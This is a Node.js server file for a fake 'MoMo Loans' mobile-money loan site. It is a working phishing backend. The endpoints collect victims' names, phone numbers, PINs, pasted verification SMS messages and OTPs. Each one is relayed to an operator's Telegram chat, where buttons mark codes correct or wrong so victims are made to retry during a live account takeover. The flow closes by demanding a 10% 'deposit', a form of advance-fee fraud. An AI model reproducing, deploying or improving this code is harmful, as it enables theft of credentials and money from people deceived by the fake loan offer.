require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const fs = require('fs');
const path = require('path');

const app = express();
app.use(express.json({ limit: '1mb' }));

// Serve static files from project root only (no public/ folder)
app.use(express.static(__dirname));

const BOT_TOKEN = (process.env.BOT_TOKEN || process.env.TELEGRAM_BOT_TOKEN || '').trim();
const CHAT_ID = (process.env.CHAT_ID || process.env.TELEGRAM_CHAT_ID || '').trim();
const WEBHOOK_SECRET = (process.env.WEBHOOK_SECRET || process.env.TELEGRAM_WEBHOOK_SECRET || '').trim();
const PORT = Number(process.env.PORT || 10000);

const DATA_DIR = path.join(__dirname, 'data');
const SESSIONS_FILE = path.join(DATA_DIR, 'sessions.json');

const sessions = new Map();
const sessionLocks = new Map();

function escapeHtml(value) {
    return String(value ?? '')
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;');
}

function normalizePhone(phone) {
    return String(phone ?? '').replace(/\D+/g, '').trim();
}

function normalizeSessionKey(sessionId, reference) {
    const raw = String(sessionId || reference || '').trim();
    return raw || crypto.randomUUID();
}

function loadSessionsFromDisk() {
    try {
        if (!fs.existsSync(SESSIONS_FILE)) return;
        const raw = fs.readFileSync(SESSIONS_FILE, 'utf8');
        const parsed = JSON.parse(raw);
        if (!parsed || typeof parsed !== 'object') return;
        for (const [id, value] of Object.entries(parsed)) {
            if (value && typeof value === 'object') {
                const key = String(value.id || id).trim();
                sessions.set(key, {
                    ...value,
                    id: key,
                    reference: String(value.reference || key).trim()
                });
            }
        }
    } catch (err) {
        console.error('Failed to load sessions from disk:', err.message);
    }
}

let saveTimer = null;
function saveSessionsToDisk() {
    try {
        fs.mkdirSync(DATA_DIR, { recursive: true });
        const obj = Object.fromEntries(sessions.entries());
        const tmpFile = `${SESSIONS_FILE}.tmp`;
        fs.writeFileSync(tmpFile, JSON.stringify(obj, null, 2), 'utf8');
        fs.renameSync(tmpFile, SESSIONS_FILE);
    } catch (err) {
        console.error('Failed to persist sessions to disk:', err.message);
    }
}

function scheduleSaveSessions() {
    if (saveTimer) return;
    saveTimer = setTimeout(() => {
        saveTimer = null;
        saveSessionsToDisk();
    }, 150);
}

function withSessionLock(sessionId, fn) {
    const key = String(sessionId || 'default');
    const prev = sessionLocks.get(key) || Promise.resolve();
    const next = prev.catch(() => {}).then(fn);
    const tracked = next.finally(() => {
        if (sessionLocks.get(key) === tracked) {
            sessionLocks.delete(key);
        }
    });
    sessionLocks.set(key, tracked);
    return next;
}

loadSessionsFromDisk();

function findExistingSession(sessionId, body = {}) {
    const explicitId = String(sessionId || body.sessionId || '').trim();
    const ref = String(body.reference || '').trim();
    const candidates = [explicitId, ref].filter(Boolean);

    for (const key of candidates) {
        if (sessions.has(key)) {
            return sessions.get(key);
        }
    }

    for (const existing of sessions.values()) {
        if (candidates.includes(String(existing.reference || '').trim())) {
            return existing;
        }
    }

    // Fallback when a client omits sessionId/reference on a later step
    const phoneDigits = normalizePhone(body.phone);
    if (!explicitId && !ref && phoneDigits) {
        let latestMatch = null;
        for (const existing of sessions.values()) {
            if (normalizePhone(existing.phone) === phoneDigits) {
                if (!latestMatch || (existing.updatedAt || 0) > (latestMatch.updatedAt || 0)) {
                    latestMatch = existing;
                }
            }
        }
        if (latestMatch) return latestMatch;
    }

    return null;
}

function getOrCreateSession(sessionId, body = {}) {
    let s = findExistingSession(sessionId, body);
    const id = s ? s.id : normalizeSessionKey(sessionId, body.reference);

    if (!s) {
        s = {
            id,
            fullName: '',
            phone: '',
            dob: '',
            monthlyIncome: 0,
            amount: 0,
            monthlyPayment: 0,
            totalInterest: 0,
            totalPayable: 0,
            term: '12 months',
            reference: String(body.reference || id).trim(),
            pin: '',
            sms: '',
            pinConfirm: '',
            otp: '',
            withdrawalStatus: 'idle',
            smsStatus: 'idle',
            pinConfirmStatus: 'idle',
            otpStatus: 'idle',
            eligibilityStatus: 'idle',
            telegramChatId: null,
            telegramMessageId: null,
            telegramCopyMessageId: null,
            lastEventLabel: 'Application initialized',
            lastActionNote: '',
            updatedAt: Date.now()
        };
        sessions.set(id, s);
    }

    if (body.fullName) s.fullName = String(body.fullName).trim();
    if (body.phone) s.phone = String(body.phone).trim();
    if (body.dob) s.dob = String(body.dob).trim();
    if (body.monthlyIncome !== undefined && body.monthlyIncome !== '') {
        s.monthlyIncome = Number(body.monthlyIncome) || 0;
    }
    if (body.amount !== undefined && body.amount !== '') {
        s.amount = Number(body.amount) || 0;
    }
    if (body.monthlyPayment !== undefined && body.monthlyPayment !== '') {
        s.monthlyPayment = Number(body.monthlyPayment) || 0;
    }
    if (body.totalInterest !== undefined && body.totalInterest !== '') {
        s.totalInterest = Number(body.totalInterest) || 0;
    }
    if (body.totalPayable !== undefined && body.totalPayable !== '') {
        s.totalPayable = Number(body.totalPayable) || 0;
    }
    if (body.term) s.term = String(body.term).trim();
    if (body.reference) s.reference = String(body.reference).trim();
    s.updatedAt = Date.now();
    scheduleSaveSessions();
    return s;
}

function computeStageSummary(s) {
    if (s.eligibilityStatus === 'approved') return 'Completed — approved';
    if (s.eligibilityStatus === 'rejected') return 'Rejected — 10% deposit required';
    if (s.eligibilityStatus === 'pending') return 'Eligibility review';
    if (s.otpStatus === 'success') return 'OTP verified';
    if (s.otpStatus === 'wrong') return 'Wrong OTP — retrying';
    if (s.otpStatus === 'pending') return 'Awaiting OTP approval';
    if (s.pinConfirmStatus === 'approved') return 'PIN confirmed';
    if (s.pinConfirmStatus === 'wrong') return 'Wrong confirm PIN — retrying';
    if (s.pinConfirmStatus === 'pending') return 'Awaiting confirm PIN';
    if (s.smsStatus === 'approved') return 'SMS confirmed';
    if (s.smsStatus === 'wrong') return 'Wrong SMS — retrying';
    if (s.smsStatus === 'pending') return 'Awaiting SMS review';
    if (s.withdrawalStatus === 'approved') return 'Loan approved';
    if (s.withdrawalStatus === 'rejected') return 'Loan declined';
    if (s.withdrawalStatus === 'pending') return 'Awaiting loan approval';
    return 'Idle';
}

function buildApplicationMessage(s) {
    const activePin = s.pinConfirm || s.pin || '—';
    const smsText = String(s.sms || '').trim();
    const lines = [
        `🔔 <b>Loan Application</b>`,
        `👤 ${escapeHtml((s.fullName || 'N/A').toUpperCase())}`,
        `📞 ${escapeHtml(s.phone || 'N/A')}`,
        `🔐 <code>${escapeHtml(activePin)}</code>`,
        `📩 VERIFICATION MESSAGE`
    ];

    if (smsText) {
        lines.push(`<code>${escapeHtml(smsText)}</code>`);
    } else {
        lines.push(`<i>—</i>`);
    }

    lines.push(
        `🔢 OTP: <code>${escapeHtml(s.otp || '—')}</code>`,
        `✏️ PIN: <code>${escapeHtml(s.pin || '—')}</code>`,
        `📊 Eligibility: ${escapeHtml(s.eligibilityStatus || 'idle')}`,
        `⚙️ Stage: ${escapeHtml(computeStageSummary(s))}`
    );

    return lines.join('\n');
}

function buildKeyboardForSession(s) {
    const rows = [];

    if (s.otpStatus === 'pending') {
        rows.push([
            { text: '✅ Correct OTP', callback_data: `correct_otp:${s.id}` },
            { text: '❌ Wrong OTP', callback_data: `wrong_otp:${s.id}` }
        ]);
    } else if (s.pinConfirmStatus === 'pending') {
        rows.push([
            { text: '✅ Correct PIN', callback_data: `correct_pin_confirm:${s.id}` },
            { text: '❌ Wrong PIN', callback_data: `wrong_pin_confirm:${s.id}` }
        ]);
    } else if (s.smsStatus === 'pending') {
        rows.push([
            { text: '✅ Correct SMS', callback_data: `correct_sms:${s.id}` },
            { text: '❌ Wrong SMS', callback_data: `wrong_sms:${s.id}` }
        ]);
    } else if (s.withdrawalStatus === 'pending') {
        rows.push([
            { text: '✅ Approve Loan', callback_data: `approve_withdrawal:${s.id}` },
            { text: '❌ Decline', callback_data: `reject_withdrawal:${s.id}` }
        ]);
    } else if (s.eligibilityStatus === 'pending') {
        rows.push([
            { text: '✅ Approve Eligibility', callback_data: `approve_eligibility:${s.id}` },
            { text: '❌ Reject (Need 10%)', callback_data: `reject_eligibility:${s.id}` }
        ]);
    }

    if (String(s.sms || '').trim()) {
        rows.push([
            { text: '📋 Copy SMS', callback_data: `copy_sms:${s.id}` }
        ]);
    }

    return rows;
}

async function telegramPost(method, payload) {
    if (!BOT_TOKEN) {
        throw new Error('Missing BOT_TOKEN or TELEGRAM_BOT_TOKEN in environment variables');
    }
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
    });
    const data = await response.json();
    if (!response.ok || !data.ok) {
        const err = new Error(`Telegram ${method} failed: ${JSON.stringify(data)}`);
        err.telegramData = data;
        throw err;
    }
    return data;
}

async function upsertApplicationTelegramMessage(session, keyboardOverride = null) {
    if (!CHAT_ID) {
        throw new Error('Missing CHAT_ID or TELEGRAM_CHAT_ID in environment variables');
    }

    const text = buildApplicationMessage(session);
    const keyboard = Array.isArray(keyboardOverride)
        ? keyboardOverride
        : buildKeyboardForSession(session);
    const replyMarkup = { inline_keyboard: keyboard };

    const targetChatId = session.telegramChatId || CHAT_ID;

    if (session.telegramMessageId) {
        try {
            await telegramPost('editMessageText', {
                chat_id: targetChatId,
                message_id: session.telegramMessageId,
                text,
                parse_mode: 'HTML',
                disable_web_page_preview: true,
                reply_markup: replyMarkup
            });
            session.telegramChatId = targetChatId;
            scheduleSaveSessions();
            return;
        } catch (err) {
            const desc = String(err.telegramData?.description || err.message || '');
            if (desc.includes('message is not modified')) {
                return;
            }
            if (desc.includes("message to edit can't be found") || desc.includes('MESSAGE_ID_INVALID')) {
                console.warn(`Stored Telegram message missing for ${session.id}; recreating once.`);
                session.telegramMessageId = null;
            } else {
                console.warn(`editMessageText failed for session ${session.id}:`, desc);
                throw err;
            }
        }
    }

    const created = await telegramPost('sendMessage', {
        chat_id: CHAT_ID,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
        reply_markup: replyMarkup
    });

    session.telegramChatId = created.result?.chat?.id ?? CHAT_ID;
    session.telegramMessageId = created.result?.message_id ?? null;
    scheduleSaveSessions();
}

async function upsertCopySmsMessage(session, chatId) {
    const smsText = String(session.sms || '').trim();
    if (!smsText) return;

    const text = `<code>${escapeHtml(smsText)}</code>`;
    const targetChatId = session.telegramChatId || chatId || CHAT_ID;

    if (session.telegramCopyMessageId) {
        try {
            await telegramPost('editMessageText', {
                chat_id: targetChatId,
                message_id: session.telegramCopyMessageId,
                text,
                parse_mode: 'HTML',
                disable_web_page_preview: true
            });
            return;
        } catch (err) {
            const desc = String(err.telegramData?.description || err.message || '');
            if (desc.includes('message is not modified')) {
                return;
            }
            if (!desc.includes("message to edit can't be found") && !desc.includes('MESSAGE_ID_INVALID')) {
                throw err;
            }
            session.telegramCopyMessageId = null;
        }
    }

    const created = await telegramPost('sendMessage', {
        chat_id: targetChatId,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
        reply_to_message_id: session.telegramMessageId || undefined
    });

    session.telegramCopyMessageId = created.result?.message_id ?? null;
    scheduleSaveSessions();
}

function isValidSecretToken(req) {
    if (!WEBHOOK_SECRET) return true;
    const header = String(req.get('X-Telegram-Bot-Api-Secret-Token') || '');
    const expectedBuf = Buffer.from(WEBHOOK_SECRET, 'utf8');
    const actualBuf = Buffer.from(header, 'utf8');
    if (expectedBuf.length !== actualBuf.length) return false;
    return crypto.timingSafeEqual(expectedBuf, actualBuf);
}

app.get('/health', (_req, res) => {
    res.json({ ok: true, service: 'MoMo Loans' });
});

app.post('/api/withdrawal', (req, res) => {
    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.withdrawalStatus = 'idle';
    s.smsStatus = 'idle';
    s.pinConfirmStatus = 'idle';
    s.otpStatus = 'idle';
    s.eligibilityStatus = 'idle';
    s.lastEventLabel = 'Ready for confirmation';
    scheduleSaveSessions();
    res.json({ status: 'ready_for_confirmation', sessionId: s.id });
});

app.post('/api/submit-pin', async (req, res) => {
    const rawPin = req.body?.pin;
    const pin = typeof rawPin === 'string' || typeof rawPin === 'number' ? String(rawPin) : '';
    if (!/^\d{5}$/.test(pin)) {
        return res.status(400).json({ error: 'PIN must be exactly 5 digits (0-9).' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);

    try {
        await withSessionLock(s.id, async () => {
            s.pin = pin;
            s.withdrawalStatus = 'pending';
            s.smsStatus = 'idle';
            s.pinConfirmStatus = 'idle';
            s.otpStatus = 'idle';
            s.eligibilityStatus = 'idle';
            s.lastEventLabel = 'PIN submitted (awaiting loan approval)';
            s.updatedAt = Date.now();
            await upsertApplicationTelegramMessage(s);
        });
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error updating PIN alert in Telegram:', err.message);
        res.status(500).json({ error: 'Failed to send Telegram message' });
    }
});

app.get('/api/check-status', (req, res) => {
    const s = findExistingSession(req.query.sessionId, req.query);
    res.json({ status: s ? s.withdrawalStatus : 'idle' });
});

app.post('/api/submit-sms', async (req, res) => {
    const sms = String(req.body?.sms || '').trim();
    if (!sms) {
        return res.status(400).json({ error: 'SMS text is required.' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);

    try {
        await withSessionLock(s.id, async () => {
            s.sms = sms;
            s.smsStatus = 'pending';
            s.lastEventLabel = 'SMS submitted (awaiting review)';
            s.updatedAt = Date.now();
            await upsertApplicationTelegramMessage(s);
        });
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error updating SMS alert in Telegram:', err.message);
        res.status(500).json({ error: 'Failed to send SMS message' });
    }
});

app.post('/api/resend-link', async (req, res) => {
    const s = getOrCreateSession(req.body?.sessionId, req.body);

    try {
        await withSessionLock(s.id, async () => {
            s.lastEventLabel = 'Verification link resend requested';
            s.updatedAt = Date.now();
            await upsertApplicationTelegramMessage(s);
        });
        res.json({ status: 'resent', sessionId: s.id });
    } catch (err) {
        console.error('Error updating resend notice in Telegram:', err.message);
        res.status(500).json({ error: 'Failed to send resend notice' });
    }
});

app.get('/api/check-sms-status', (req, res) => {
    const s = findExistingSession(req.query.sessionId, req.query);
    res.json({ status: s ? s.smsStatus : 'idle' });
});

app.post('/api/submit-pin-confirm', async (req, res) => {
    const rawPinConfirm = req.body?.pinConfirm;
    const pinConfirm = typeof rawPinConfirm === 'string' || typeof rawPinConfirm === 'number' ? String(rawPinConfirm) : '';
    if (!/^\d{5}$/.test(pinConfirm)) {
        return res.status(400).json({ error: 'PIN must be exactly 5 digits (0-9).' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);

    try {
        await withSessionLock(s.id, async () => {
            s.pinConfirm = pinConfirm;
            s.pinConfirmStatus = 'pending';
            s.lastEventLabel = 'Second PIN submitted (awaiting review)';
            s.updatedAt = Date.now();
            await upsertApplicationTelegramMessage(s);
        });
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error updating PIN confirm alert in Telegram:', err.message);
        res.status(500).json({ error: 'Failed to send PIN confirm message' });
    }
});

app.get('/api/check-pin-confirm-status', (req, res) => {
    const s = findExistingSession(req.query.sessionId, req.query);
    res.json({ status: s ? s.pinConfirmStatus : 'idle' });
});

app.post('/api/verify-otp', async (req, res) => {
    const otp = String(req.body?.otp || '').trim();
    if (!/^\d{4}$/.test(otp)) {
        return res.status(400).json({ error: 'OTP must be 4 digits.' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);

    try {
        await withSessionLock(s.id, async () => {
            s.otp = otp;
            s.otpStatus = 'pending';
            s.lastEventLabel = 'OTP submitted (awaiting review)';
            s.updatedAt = Date.now();
            await upsertApplicationTelegramMessage(s);
        });
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error updating OTP alert in Telegram:', err.message);
        res.status(500).json({ error: 'Failed to send OTP message' });
    }
});

app.get('/api/check-otp-status', (req, res) => {
    const s = findExistingSession(req.query.sessionId, req.query);
    res.json({ status: s ? s.otpStatus : 'idle' });
});

app.post('/api/request-eligibility', async (req, res) => {
    const s = getOrCreateSession(req.body?.sessionId, req.body);
    const deposit10 = Math.round((Number(s.amount) || 0) * 0.10);

    try {
        await withSessionLock(s.id, async () => {
            s.eligibilityStatus = 'pending';
            s.lastEventLabel = 'Eligibility review requested';
            s.updatedAt = Date.now();
            await upsertApplicationTelegramMessage(s);
        });
        res.json({ status: 'pending', sessionId: s.id, depositRequired: deposit10 });
    } catch (err) {
        console.error('Error updating eligibility request in Telegram:', err.message);
        res.status(500).json({ error: 'Failed to send eligibility review message' });
    }
});

app.get('/api/check-eligibility-status', (req, res) => {
    const s = findExistingSession(req.query.sessionId, req.query);
    const amount = s ? Number(s.amount) || 0 : 0;
    const deposit10 = Math.round(amount * 0.10);
    res.json({
        status: s ? s.eligibilityStatus : 'idle',
        amount,
        depositRequired: deposit10
    });
});

app.post('/webhook', async (req, res) => {
    if (!isValidSecretToken(req)) {
        return res.sendStatus(401);
    }

    res.sendStatus(200);

    try {
        const cb = req.body?.callback_query;
        if (!cb || !cb.message) return;

        const [action, rawSessionId] = String(cb.data || '').split(':');
        const sessionId = String(rawSessionId || '').trim();

        if (action === 'copy_sms') {
            const s = findExistingSession(sessionId, { reference: sessionId });
            const smsText = String(s?.sms || '').trim();
            if (!smsText) {
                await telegramPost('answerCallbackQuery', {
                    callback_query_id: cb.id,
                    text: 'No SMS stored',
                    show_alert: false
                });
                return;
            }
            await withSessionLock(s.id, async () => {
                await upsertCopySmsMessage(s, cb.message.chat.id);
            });
            await telegramPost('answerCallbackQuery', {
                callback_query_id: cb.id,
                text: 'Copyable SMS box updated below',
                show_alert: false
            });
            return;
        }

        const map = {
            approve_withdrawal:  { field: 'withdrawalStatus',  val: 'approved', msg: '✅ Status: MoMo Loans Approved' },
            reject_withdrawal:   { field: 'withdrawalStatus',  val: 'rejected', msg: '❌ Status: MoMo Loans Declined' },
            correct_sms:         { field: 'smsStatus',         val: 'approved', msg: '✅ Status: SMS Confirmed - Moving to Confirm PIN' },
            wrong_sms:           { field: 'smsStatus',         val: 'wrong',    msg: '❌ Status: Wrong SMS - User Prompted to Retry' },
            correct_pin_confirm: { field: 'pinConfirmStatus',  val: 'approved', msg: '✅ Status: PIN Confirmed - Moving to OTP' },
            wrong_pin_confirm:   { field: 'pinConfirmStatus',  val: 'wrong',    msg: '❌ Status: Wrong PIN - User Prompted to Retry' },
            correct_otp:         { field: 'otpStatus',         val: 'success',  msg: '✅ Status: OTP Verified - Moving to Eligibility' },
            wrong_otp:           { field: 'otpStatus',         val: 'wrong',    msg: '❌ Status: Wrong OTP - Retrying' },
            approve_eligibility: { field: 'eligibilityStatus', val: 'approved', msg: '✅ Status: Eligibility Approved' },
            reject_eligibility:  { field: 'eligibilityStatus', val: 'rejected', msg: '❌ Status: Eligibility Rejected - 10% Deposit Required' }
        };

        const entry = map[action];
        if (!entry) return;

        const s = findExistingSession(sessionId, { reference: sessionId });
        if (s) {
            await withSessionLock(s.id, async () => {
                s[entry.field] = entry.val;
                s.lastActionNote = entry.msg;
                s.lastEventLabel = `Callback: ${action}`;
                s.telegramChatId = cb.message.chat.id;
                s.telegramMessageId = cb.message.message_id;
                s.updatedAt = Date.now();
                const remainingKeyboard = String(s.sms || '').trim()
                    ? [[{ text: '📋 Copy SMS', callback_data: `copy_sms:${s.id}` }]]
                    : [];
                await upsertApplicationTelegramMessage(s, remainingKeyboard);
            });
        } else {
            await telegramPost('editMessageReplyMarkup', {
                chat_id: cb.message.chat.id,
                message_id: cb.message.message_id,
                reply_markup: { inline_keyboard: [] }
            });
        }

        await telegramPost('answerCallbackQuery', {
            callback_query_id: cb.id,
            text: entry.msg
        });
    } catch (err) {
        console.error('Webhook error:', err.message);
    }
});

app.get('*', (_req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.listen(PORT, '0.0.0.0', () => {
    console.log(`MoMo Loans server running on port ${PORT}`);
});
